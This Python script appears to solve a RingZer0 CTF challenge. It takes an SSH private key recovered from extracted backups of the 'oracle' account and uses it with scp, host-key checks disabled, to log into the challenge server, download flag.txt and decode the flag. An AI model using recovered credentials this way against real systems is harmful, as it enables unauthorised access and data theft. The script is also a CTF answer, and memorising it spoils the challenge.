#!/usr/bin/env python3
import base64
import os
import secrets
import shutil
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent
KEY = ROOT / "oracle_id_rsa"
OUTDIR = ROOT / "verify_download"
NONCE = os.environ.get("VERIFY_NONCE") or secrets.token_hex(12)

if not KEY.exists():
    src = ROOT / "extracted/c074fa6ec17bb35e168366c43cf4cd19/home/oracle/.ssh/id_rsa"
    if not src.exists():
        raise SystemExit("missing recovered oracle key; run analyze_backups.sh first")
    shutil.copyfile(src, KEY)
KEY.chmod(0o600)

OUTDIR.mkdir(exist_ok=True)
target = OUTDIR / "flag.txt"
cmd = [
    "scp",
    "-i", str(KEY),
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "LogLevel=ERROR",
    "-o", "PreferredAuthentications=publickey",
    "-P", "10148",
    "oracle@challenges.ringzer0ctf.com:/home/oracle/flag.txt",
    str(target),
]
subprocess.run(cmd, check=True)
raw = target.read_bytes().strip()
flag = base64.b64decode(raw).decode("ascii")
if not flag.startswith("FLAG-"):
    raise SystemExit(f"decoded value does not match flag format: {flag!r}")
print(f"NONCE={NONCE}")
print(f"FLAG={flag}")
